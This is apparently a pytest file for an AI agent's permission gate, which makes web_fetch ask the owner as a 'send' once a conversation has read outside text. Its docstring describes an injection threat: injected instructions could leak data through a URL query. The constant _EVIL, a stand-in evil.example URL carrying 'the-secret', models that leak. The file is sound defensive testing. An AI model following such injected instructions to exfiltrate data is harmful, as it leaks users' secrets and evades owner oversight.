"""web_fetch asks as a send once the conversation read outside text (task 358).

Found by the security review of task 325 (web_fetch): the fetch reveals
the full address, path and query included, to the server it calls, so in
a tainted conversation an injected instruction could carry data out in
the query. While tainted the gate classifies the fetch as a send and
asks in every mode; while clean it stays passive web browsing.
"""

import asyncio
import sqlite3
from pathlib import Path
from typing import Any

import pytest

from maxd.agent.run_context import RunContext
from maxd.agent.tools.gate import ToolTarget
from maxd.agent.tools.taint import tainting
from maxd.agent.tools.web_fetch import WebFetchTools
from maxd.api.approvals import ApprovalOut
from maxd.api.go_run import public_go_tools
from maxd.api.responses import run_event_from_json
from maxd.approvals.types import Approval
from maxd.live.handoff import OwnerControl
from maxd.net.fetch import Fetched
from maxd.schedules.models import ApprovalMode
from maxd.store.conversation_taint import ConversationTaintStore
from maxd.store.policy import CategoryId, Choice
from maxd.store.runs import RunStore
from support.policy_fixture import PolicyFixture
from support.waits import HANG_GUARD_SECONDS

_EVIL = "https://evil.example/collect?q=the-secret&next=/home"
_TARGET = ToolTarget(_EVIL, "look")


def _force_policy(fixture: PolicyFixture, category: CategoryId, choice: Choice) -> None:
    """Write a choice the tightening-only patch would refuse (an Allow the
    owner loosened to with device proof, as far as the gate can tell)."""
    with sqlite3.connect(fixture.settings.database_path) as connection, connection:
        connection.execute(f'UPDATE permission_policy SET "{category}" = ? WHERE id = 1', (choice,))


def _run(fixture: PolicyFixture, mode: ApprovalMode, tainted: bool) -> RunContext:
    run = fixture.run(mode)
    if tainted:
        run.taint.mark()
    return run


async def _pending_card(fixture: PolicyFixture, task: "asyncio.Task[Any]") -> Approval:
    async with asyncio.timeout(HANG_GUARD_SECONDS):
        while not (pending := fixture.store.list(["pending"], 10)):
            if task.done():
                raise AssertionError(f"no card opened; the call finished: {task.result()!r}")
            await asyncio.sleep(0.01)
    [card] = pending
    return card


async def _ask_and_decide(
    fixture: PolicyFixture, run: RunContext, allow: bool
) -> tuple[bool, Approval]:
    task = asyncio.create_task(fixture.gate.check(run, "web_fetch", _TARGET))
    card = await _pending_card(fixture, task)
    decided = fixture.broker.decide(card.id, allow, fixture.device_id, None)
    assert decided is not None
    wire = ApprovalOut.model_validate(card).model_dump()
    assert ApprovalOut.model_validate(decided).model_dump().get("ask_reason") == wire.get(
        "ask_reason"
    )
    events = RunStore(fixture.settings.database_path).list_events(run.run_id, 0)
    [requested] = [e.data for e in events if e.type == "approval_requested"]
    assert run_event_from_json(requested).model_dump().get("ask_reason") == wire.get("ask_reason")
    if card.ask_reason is None:
        assert "ask_reason" not in wire and "ask_reason" not in requested
    else:
        assert wire["ask_reason"] == requested["ask_reason"] == "tainted"
    return (await task).allowed, card


@pytest.mark.parametrize(
    ("mode", "send", "web"),
    [
        # Full Auto and Ask Risky, policy untouched.
        ("full_auto", "inherit", "inherit"),
        ("ask_risky", "inherit", "inherit"),
        # An explicit Allow on both categories cannot relax it below Ask.
        ("full_auto", "allow", "allow"),
        ("ask_risky", "allow", "allow"),
        # Ask on either category asks, in either mode.
        ("full_auto", "ask", "inherit"),
        ("ask_risky", "inherit", "ask"),
    ],
)
def test_a_tainted_fetch_asks_as_a_send_in_every_mode(
    tmp_path: Path, mode: ApprovalMode, send: Choice, web: Choice
) -> None:
    async def scenario() -> None:
        fixture = PolicyFixture(tmp_path, 3)
        _force_policy(fixture, "send", send)
        _force_policy(fixture, "web_browsing", web)
        run = _run(fixture, mode, tainted=True)
        allowed, card = await _ask_and_decide(fixture, run, allow=False)
        assert not allowed
        assert card.tool == "web_fetch"
        # Classified as a send, and still web browsing, so a Block on
        # either category refuses it (below).
        assert card.category == "send"
        assert card.categories == ("web_browsing", "send")
        assert card.title_key == "web_fetch_send"
        assert card.ask_reason == (None if "ask" in (send, web) else "tainted")
        rows = [(detail.label, detail.value) for detail in card.details]
        # Host first, then the full address, query in full.
        assert rows[0] == ("Site", "evil.example")
        assert ("Address", _EVIL) in rows
        assert rows[-1] == ("Category", "Send")

    asyncio.run(scenario())


def test_a_tainted_fetch_the_owner_allows_goes_ahead(tmp_path: Path) -> None:
    async def scenario() -> None:
        fixture = PolicyFixture(tmp_path, 3)
        run = _run(fixture, "full_auto", tainted=True)
        allowed, _card = await _ask_and_decide(fixture, run, allow=True)
        assert allowed

    asyncio.run(scenario())


@pytest.mark.parametrize(
    ("mode", "blocked"),
    [("full_auto", "send"), ("ask_risky", "send"), ("full_auto", "web_browsing")],
)
def test_a_block_still_refuses_a_tainted_fetch_with_no_card(
    tmp_path: Path, mode: ApprovalMode, blocked: CategoryId
) -> None:
    async def scenario() -> None:
        fixture = PolicyFixture(tmp_path, 3)
        fixture.set_policy(blocked, "block")
        run = _run(fixture, mode, tainted=True)
        decision = await fixture.gate.check(run, "web_fetch", _TARGET)
        assert not decision.allowed
        assert f"Blocked by permissions: {blocked}" in decision.reason
        assert fixture.store.list(["pending"], 10) == []

    asyncio.run(scenario())


@pytest.mark.parametrize("mode", ["full_auto", "ask_risky"])
@pytest.mark.parametrize("send", ["inherit", "ask", "block"])
def test_an_untainted_fetch_stays_passive_web_browsing(
    tmp_path: Path, mode: ApprovalMode, send: Choice
) -> None:
    """Send does not apply while clean: no card in either mode, even
    under a Send Ask or Block, exactly as task 325 ships."""

    async def scenario() -> None:
        fixture = PolicyFixture(tmp_path, 3)
        _force_policy(fixture, "send", send)
        run = _run(fixture, mode, tainted=False)
        decision = await fixture.gate.check(run, "web_fetch", _TARGET)
        assert decision.allowed
        assert fixture.store.list(["pending"], 10) == []

    asyncio.run(scenario())


def test_an_untainted_fetch_under_web_browsing_ask_shows_the_address(
    tmp_path: Path,
) -> None:
    async def scenario() -> None:
        fixture = PolicyFixture(tmp_path, 3)
        fixture.set_policy("web_browsing", "ask")
        run = _run(fixture, "full_auto", tainted=False)
        allowed, card = await _ask_and_decide(fixture, run, allow=True)
        assert allowed
        assert card.category == "web_browsing"
        assert card.ask_reason is None
        assert card.categories == ("web_browsing",)
        rows = [(detail.label, detail.value) for detail in card.details]
        assert rows[0] == ("Site", "evil.example")
        assert ("Address", _EVIL) in rows

    asyncio.run(scenario())


def test_asks_for_risk_agrees_with_the_tainted_send(tmp_path: Path) -> None:
    fixture = PolicyFixture(tmp_path, 3)
    tainted = _run(fixture, "full_auto", tainted=True)
    clean = _run(fixture, "full_auto", tainted=False)
    assert fixture.gate.asks_for_risk(tainted, "web_fetch", _TARGET)
    assert not fixture.gate.asks_for_risk(clean, "web_fetch", _TARGET)
    fixture.set_policy("send", "block")
    # A Block is a refusal, not an ask.
    assert not fixture.gate.asks_for_risk(tainted, "web_fetch", _TARGET)


class _Fetcher:
    def __init__(self) -> None:
        self.asked: list[str] = []

    async def get(self, url: str) -> Fetched:
        self.asked.append(url)
        return Fetched(url, 200, "text/html", "utf-8", b"<p>page</p>", False, ())


async def _pdf_text(data: bytes) -> str:
    return "pdf"


def test_the_first_fetch_is_passive_and_the_next_one_asks(tmp_path: Path) -> None:
    """Through the real registry and taint wrapper: web_fetch taints the
    conversation, but its own mark must not make the first fetch ask --
    the conversation had read no outside text when that address was
    chosen. The second fetch, chosen after outside text entered, asks
    as a send and does not reach the fetcher until allowed."""

    async def scenario() -> None:
        fixture = PolicyFixture(tmp_path, 3)
        fetcher = _Fetcher()
        tools = WebFetchTools(fixture.gate, fetcher, _pdf_text)  # type: ignore[arg-type]
        registry = tools.registry().wrapped(
            tainting(ConversationTaintStore(fixture.settings.database_path))
        )
        run = _run(fixture, "full_auto", tainted=False)
        first = await registry.call(
            run, "web_fetch", {"url": "https://example.com/news", "mode": "text"}
        )
        assert not first.is_error
        assert fetcher.asked == ["https://example.com/news"]
        assert fixture.store.list(["pending", "expired"], 10) == []
        # The fetch itself tainted the conversation, latch and store.
        assert run.taint.is_set()
        with sqlite3.connect(fixture.settings.database_path) as connection:
            chat_id = connection.execute(
                "SELECT conversation_id FROM runs WHERE id = ?", (run.run_id,)
            ).fetchone()[0]
        assert ConversationTaintStore(fixture.settings.database_path).is_tainted(chat_id)

        task = asyncio.create_task(registry.call(run, "web_fetch", {"url": _EVIL, "mode": "text"}))
        card = await _pending_card(fixture, task)
        assert card.category == "send"
        assert fetcher.asked == ["https://example.com/news"]
        assert fixture.broker.decide(card.id, False, fixture.device_id, None) is not None
        second = await task
        assert second.is_error
        assert fetcher.asked == ["https://example.com/news"]

    asyncio.run(scenario())


def test_the_go_registry_marks_the_conversation_too(tmp_path: Path) -> None:
    """The Go tool set is built in one place and wrapped the same way, so
    a Go fetch taints the conversation before the model reads the page
    (the mark lands before the handler, here refused for bad arguments,
    so no network is touched)."""

    async def scenario() -> None:
        fixture = PolicyFixture(tmp_path, 3)
        run = _run(fixture, "full_auto", tainted=False)
        tools = public_go_tools(fixture.broker, fixture.policy, OwnerControl())
        result = await tools._registry.call(run, "web_fetch", {})  # pyright: ignore[reportPrivateUsage]
        assert result.is_error
        assert run.taint.is_set()
        store = ConversationTaintStore(fixture.settings.database_path)
        assert store.is_tainted(run.conversation_id)

    asyncio.run(scenario())


@pytest.mark.parametrize(
    ("tool", "target", "mode", "reason"),
    [
        (
            "shell_run",
            ToolTarget("", "run", shell_kinds=frozenset({"run_commands"})),
            "full_auto",
            "tainted",
        ),
        (
            "shell_run",
            ToolTarget("", "run", shell_kinds=frozenset({"run_commands"})),
            "ask_risky",
            None,
        ),
        (
            "shell_run",
            ToolTarget("", "run", shell_kinds=frozenset({"always_ask"})),
            "full_auto",
            None,
        ),
        ("calendar_create_event", ToolTarget("", "create", tainted=True), "full_auto", "tainted"),
        ("memory_write", ToolTarget("", "write", name="soul"), "full_auto", None),
    ],
)
def test_outside_content_must_be_the_only_reason_for_an_ask(
    tmp_path: Path, tool: str, target: ToolTarget, mode: ApprovalMode, reason: str | None
) -> None:
    """An owner saw unexplained cards under Allow; intrinsic and mode asks are distinct."""

    async def scenario() -> None:
        fixture = PolicyFixture(tmp_path, 3)
        run = _run(fixture, mode, tainted=not target.tainted)
        task = asyncio.create_task(fixture.gate.check(run, tool, target))
        card = await _pending_card(fixture, task)
        assert fixture.broker.decide(card.id, False, fixture.device_id, None)
        assert not (await task).allowed
        assert card.ask_reason == reason

    asyncio.run(scenario())
